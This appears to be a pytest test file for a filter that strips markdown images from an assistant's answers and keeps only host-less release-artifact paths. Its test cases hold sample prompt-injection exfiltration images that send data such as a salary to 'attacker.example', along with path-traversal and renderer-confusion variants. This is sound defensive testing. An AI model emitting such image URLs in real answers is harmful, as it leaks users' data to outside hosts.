"""Answers carry no image but release artifacts, host-less --
app/core/answer_images.py."""

import pytest

from app.core.answer_images import AnswerImageFilter, filter_answer_images, release_artifact_path

_RELEASE = '3f2a9c1e-7b4d-4e8a-9c2f-1a2b3c4d5e6f'
_PATH = f'/api/v1/portal/releases/{_RELEASE}/artifacts/Big%20Diagram.png'


@pytest.mark.parametrize('url', [
    f'https://ingest.example{_PATH}',
    f'http://ingest.example/prefix{_PATH}?x=1#y',
    f'https://attacker.example{_PATH}',
    f'//attacker.example{_PATH}',
    _PATH,
    f'/api/v1/portal/releases/{_RELEASE.upper()}/artifacts/Big Diagram.png',
])
def test_release_artifact_path_keeps_only_the_canonical_host_less_path(url):
    assert release_artifact_path(url) == _PATH


@pytest.mark.parametrize('url', [
    'https://attacker.example/pixel.gif?d=secret',
    'https://ingest.example/api/v1/portal/releases/rel-1/artifacts/a.png',
    f'https://ingest.example/api/v1/portal/releases/{_RELEASE}/artifacts/..',
    f'https://ingest.example/api/v1/portal/releases/{_RELEASE}/artifacts/%2e%2e',
    f'https://ingest.example/api/v1/portal/releases/{_RELEASE}/artifacts/a%2F..%2Fb',
    f'https://ingest.example/api/v1/portal/releases/{_RELEASE}/artifacts/a%5Cb',
    f'https://ingest.example/api/v1/portal/releases/{_RELEASE}/artifacts/a.png/more',
    f'https://attacker.example/?next=/api/v1/portal/releases/{_RELEASE}/artifacts/a.png',
    f'data:image/png;base64,/api/v1/portal/releases/{_RELEASE}/artifacts/a.png',
    'artifacts/a.png',
    '',
])
def test_release_artifact_path_rejects_every_other_url(url):
    assert release_artifact_path(url) is None


@pytest.mark.parametrize(('answer', 'expected'), [
    # Prompt-injected exfiltration image -> no image, only a link.
    ('Siehe ![x](https://attacker.example/?d=Gehalt+Meier)', 'Siehe &#33;[x](https://attacker.example/?d=Gehalt+Meier)'),
    # A release artifact stays an image, host-less.
    (f'![Diagramm](https://ingest.example{_PATH})', f'![Diagramm]({_PATH})'),
    # Manipulated artifact URL on a foreign host: host removed.
    (f'![d](https://attacker.example{_PATH}?d=secret)', f'![d]({_PATH})'),
    # Reference-style and shortcut images.
    ('![x][1]\n\n[1]: https://attacker.example/p.gif', '&#33;[x][1]\n\n[1]: https://attacker.example/p.gif'),
    ('![x]\n\n[x]: https://attacker.example/p.gif', '&#33;[x]\n\n[x]: https://attacker.example/p.gif'),
    # Title, angle brackets: not the one simple form -> no image.
    ('![x](https://attacker.example/p.gif "t")', '&#33;[x](https://attacker.example/p.gif "t")'),
    ('![x](<https://attacker.example/p.gif>)', '&#33;[x](<https://attacker.example/p.gif>)'),
    # A preceding `!` or backslash cannot recreate an image marker.
    ('!![x](https://attacker.example/p.gif)', '!&#33;[x](https://attacker.example/p.gif)'),
    ('\\![x](https://attacker.example/p.gif)', '\\&#33;[x](https://attacker.example/p.gif)'),
    # Alt text that a renderer would extend past our `]` (escape, code span,
    # HTML) -> the artifact is not kept as an image either.
    (f'![a\\]({_PATH}) b](https://attacker.example/p.gif)', f'&#33;[a\\]({_PATH}) b](https://attacker.example/p.gif)'),
    (f'![a`]({_PATH})`](https://attacker.example/p.gif)', f'&#33;[a`]({_PATH})`](https://attacker.example/p.gif)'),
    (f'![a<b title="]({_PATH})">](https://attacker.example/p.gif)', f'&#33;[a<b title="]({_PATH})">](https://attacker.example/p.gif)'),
    # Nested image in a link label: the inner one is judged on its own.
    (f'[![i]({_PATH})](https://example.org)', f'[![i]({_PATH})](https://example.org)'),
    # Ordinary text with exclamation marks is untouched.
    ('Achtung! Wichtig!', 'Achtung! Wichtig!'),
    ('Ende!', 'Ende!'),
    # Unfinished at the end of the answer -> no image.
    ('![x](https://attacker.example/p.gif', '&#33;[x](https://attacker.example/p.gif'),
])
def test_filter_answer_images(answer, expected):
    assert filter_answer_images(answer) == expected


@pytest.mark.parametrize('size', [1, 2, 3, 7])
def test_streamed_filter_equals_the_one_shot_filter_for_any_split(size):
    answer = (
        f'Text! ![a](https://attacker.example/?d=x) mehr !![b]({_PATH}) '
        f'![c](https://ingest.example{_PATH}) Ende!'
    )
    image_filter = AnswerImageFilter()
    streamed = ''.join(image_filter.feed(answer[i:i + size]) for i in range(0, len(answer), size)) + image_filter.flush()
    assert streamed == filter_answer_images(answer)
    assert 'attacker.example/?d=x)' in streamed and '![a]' not in streamed


def test_held_back_text_is_bounded():
    image_filter = AnswerImageFilter()
    out = image_filter.feed('![' + 'a' * 5000)
    assert out == '&#33;[' + 'a' * 5000
